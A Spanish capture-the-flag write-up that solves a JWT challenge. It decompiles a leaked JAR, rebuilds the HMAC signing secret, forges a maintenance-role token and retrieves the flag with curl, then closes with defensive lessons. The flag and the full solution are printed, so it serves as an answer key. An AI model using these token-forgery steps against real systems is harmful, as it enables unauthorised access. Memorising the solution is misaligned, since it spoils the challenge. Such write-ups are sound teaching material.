**🌐 [English](README.md) · Español**

# 05 · Maintenance token

> El JAR que dejaron en la página de herramientas contiene la receta de la clave que protege la flag.

| | |
|---|---|
| **Táctica** | Credential Access (TA0006) |
| **Técnica** | T1552 — Unsecured Credentials |
| **Dificultad** | Medio |
| **Puntos** | 65 |
| **Autora** | Paula Romero ([PaulaR17](https://github.com/PaulaR17)) |

![cover](./cover.jpg)

---

## Escenario

Durante un incidente de seguridad, Synarchy activó su consola de mantenimiento interna. El portal (`/portal/`) parece tener control de acceso, pero los ingenieros dejaron artefactos de compilación internos accesibles públicamente. Esos artefactos contienen la lógica exacta que el servidor utiliza para derivar su secreto de firma. Tu objetivo: comprender la cadena de validación, reconstruir el secreto, falsificar un JWT con rol de mantenimiento y recuperar el informe del incidente.

---

## Qué se te entrega

Una aplicación web en ejecución. Sin credenciales, sin código fuente entregado directamente. El punto de entrada es la raíz del sitio.

---

## Reconocimiento

### 1. Explorar la superficie pública

El sitio tiene varias páginas accesibles sin autenticación:

| Ruta | Contenido |
|---|---|
| `/` | Página de inicio |
| `/status/` | Estado del sistema — **pista clave aquí** |
| `/docs/` | Documentación |
| `/tools/` | Artefactos de compilación internos |
| `/old/` | Siempre 403 (trampa deliberada — ignórala) |
| `/portal/` | Protegido — requiere un JWT con rol de mantenimiento |

### 2. Leer el código fuente de `/status/`

Visualiza el código fuente HTML de `/status/`. Cerca del final encontrarás un comentario:

```html
<!-- session: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYXVkaXQiLCJyb2xlIjoiZ3Vlc3QiLCJpYXQiOjE3NzAwNDk3MDgsImV4cCI6MTc3MDY1NDUwOH0.z_7aD7okIwKmlBALxENIoKOB6qrx6xN-5K8YIgZkN94 -->
```

Decodifica el payload (base64url del segmento central):

```json
{"user":"audit","role":"guest","iat":1770049708,"exp":1770654508}
```

El algoritmo es **HS256** y el rol es `guest`. El texto de la página de estado indica:

> El acceso a la consola interna está restringido a sesiones de mantenimiento (`maintenance`). Las sesiones estándar no tienen privilegios suficientes.

Por tanto, necesitas un JWT con `"role":"maintenance"`. También necesitas el secreto de firma HMAC-SHA256.

### 3. Acceder a `/portal/`

```http
GET /portal/ HTTP/1.1
```

```
Maintenance privileges required.
```

Confirmado: necesitas un JWT válido, no cualquier token.

### 4. Encontrar el JAR en `/tools/`

La página `/tools/` lista un artefacto:

```
MaintenanceTokenGen.jar   (enlace de descarga)
readme.txt                (enlace de descarga)
```

`readme.txt` deja una pista deliberada: *"Some builds include placeholder logic or non-functional helper methods."* Es una indicación para leer el código con atención en lugar de simplemente ejecutar el JAR.

---

## Solución paso a paso

### Paso 1 — Decompilar el JAR

Descarga `MaintenanceTokenGen.jar` y decompílalo con **jadx**, **CFR** o **procyon**:

```bash
# jadx (GUI o CLI)
jadx MaintenanceTokenGen.jar -d out/

# o CFR
java -jar cfr.jar MaintenanceTokenGen.jar --outputdir out/
```

Encontrarás una clase: `TokenGen`.

### Paso 2 — Leer `TokenGen.java` con atención

```java
public class TokenGen {

    // Pista falsa (trampa):
    private static final String DECOY = "subnode-04";   // <-- decoy, ignore

    private static final String BASE = "synarchy-maint";
    private static final String SALT = "subnode-05";    // <-- real value

    public static String buildSecret() throws Exception {
        String raw = BASE + ":" + SALT;   // "synarchy-maint:subnode-05"
        String md5 = md5Hex(raw);
        return md5.substring(0, 16);      // first 16 hex chars of the MD5
    }

    // Trampa extra: función que parece útil pero devuelve basura
    public static String debugSecret() throws Exception {
        return md5Hex(BASE + ":" + DECOY).substring(0, 16);  // uses subnode-04 (wrong!)
    }
}
```

Dos cosas a tener en cuenta:

1. `DECOY = "subnode-04"` solo se usa en `debugSecret()`, que el comentario etiqueta explícitamente como trampa. Si ejecutas el `main()` del JAR, no imprime nada útil — dice "This tool is not intended to run standalone."
2. `buildSecret()` es la derivación real: `md5("synarchy-maint:subnode-05")`, toma los primeros 16 caracteres hexadecimales.

El servidor (`server.js`) lo confirma exactamente:

```javascript
function buildSecret() {
  const raw = "synarchy-maint:subnode-05";
  const md5 = crypto.createHash("md5").update(raw, "utf8").digest("hex");
  return md5.substring(0, 16);
}
```

### Paso 3 — Calcular el secreto

```python
import hashlib
secret = hashlib.md5(b"synarchy-maint:subnode-05").hexdigest()[:16]
print(secret)
```

**Salida:**

```
7899c32adb049c86
```

Esa es la clave de firma HMAC. (Si hubieras usado `subnode-04` en su lugar —el señuelo— obtendrías una cadena de 16 caracteres diferente y todos los tokens que falsifiques fallarían la verificación con `Invalid token`.)

### Paso 4 — Falsificar el JWT de mantenimiento

**Opción A — PyJWT (Python):**

```python
import jwt  # pip install PyJWT

SECRET = "7899c32adb049c86"
token = jwt.encode({"role": "maintenance"}, SECRET, algorithm="HS256")
print(token)
```

Salida real al ejecutar esto:

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJyb2xlIjoibWFpbnRlbmFuY2UifQ.9Py_x0eCyEBRNirxCzH5OIZwYfFttD0xAsbrngiVbe0
```

**Opción B — jwt.io (navegador):**

1. Ve a [jwt.io](https://jwt.io).
2. Selecciona **HS256**.
3. Establece la cabecera en `{"alg":"HS256","typ":"JWT"}`.
4. Establece el payload en `{"role":"maintenance"}`.
5. Establece el secreto en `7899c32adb049c86` (asegúrate de que "secret base64 encoded" esté **desmarcado**).
6. Copia el JWT codificado del panel izquierdo.

### Paso 5 — Enviar el token y recuperar la flag

El servidor acepta el JWT como cabecera `Bearer` o como cookie `token`:

```bash
TOKEN="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJyb2xlIjoibWFpbnRlbmFuY2UifQ.9Py_x0eCyEBRNirxCzH5OIZwYfFttD0xAsbrngiVbe0"

# Mediante cabecera Authorization
curl -H "Authorization: Bearer $TOKEN" http://<host>/portal/flag.txt

# Mediante cookie (también funciona)
curl -H "Cookie: token=$TOKEN" http://<host>/portal/flag.txt
```

El servidor valida con:

```javascript
const payload = jwt.verify(token, buildSecret(), { algorithms: ["HS256"] });
if (payload.role !== "maintenance") {
  return res.status(403).send("Maintenance privileges required.");
}
```

Ambas comprobaciones pasan: la firma es válida (secreto correcto) y `payload.role === "maintenance"`. Se entrega la flag.

---

## Flag

```
flag{JWT_M41NT3N4NC3_UNL0CK3D}
```

---

## Lección defensiva

Este reto demuestra varias debilidades acumuladas, cualquiera de las cuales habría impedido la explotación:

1. **No distribuyas lógica de derivación de secretos en artefactos descargables por el cliente.** El JAR es de descarga pública. Contiene el algoritmo exacto y todos los parámetros necesarios para reconstruir la clave de firma. En cuanto un atacante tiene `buildSecret()`, todo está perdido.

2. **No derives secretos de firma JWT a partir de cadenas cortas, estáticas y predecibles.** `md5("synarchy-maint:subnode-05")` es un hash de 128 bits de una cadena de estructura conocida. La salida es de solo 64 bits (se usan 16 caracteres hexadecimales). Tanto NIST SP 800-107 como RFC 7518 §3.2 exigen que las claves HMAC-SHA256 sean al menos 256 bits de datos aleatorios de alta entropía, generados en el servidor y nunca expuestos.

3. **Un señuelo no sustituye una buena higiene de secretos.** `debugSecret()` usando `subnode-04` podría ralentizar a un atacante descuidado unos minutos, pero cualquiera que lea el código hasta el final ve el comentario `// <- el bueno` junto a `subnode-05`. La seguridad por oscuridad no es seguridad.

4. **HS256 con una clave recuperable equivale a no tener autenticación.** Si la clave es conocida, cualquiera puede falsificar cualquier payload (`role`, `admin`, `iat`, `exp`, etc.) sin ninguna interacción con el servidor.

**Solución:** genera el secreto JWT como `crypto.randomBytes(32)` en el primer arranque, almacénalo en un gestor de secretos o variable de entorno, y nunca incluyas ninguna parte de la derivación en el código distribuido.

---

## Herramientas

| Herramienta | Finalidad |
|---|---|
| Browser / DevTools | Navegar el sitio, leer comentarios del código fuente HTML |
| dirb / ffuf | Enumeración de directorios para descubrir `/tools/` |
| jadx (o CFR / procyon) | Decompilar `MaintenanceTokenGen.jar` |
| Python `hashlib` | Calcular `md5("synarchy-maint:subnode-05")[:16]` |
| PyJWT / jwt.io | Falsificar el JWT de mantenimiento firmado con HS256 |
| curl | Enviar el token falsificado y recuperar la flag |
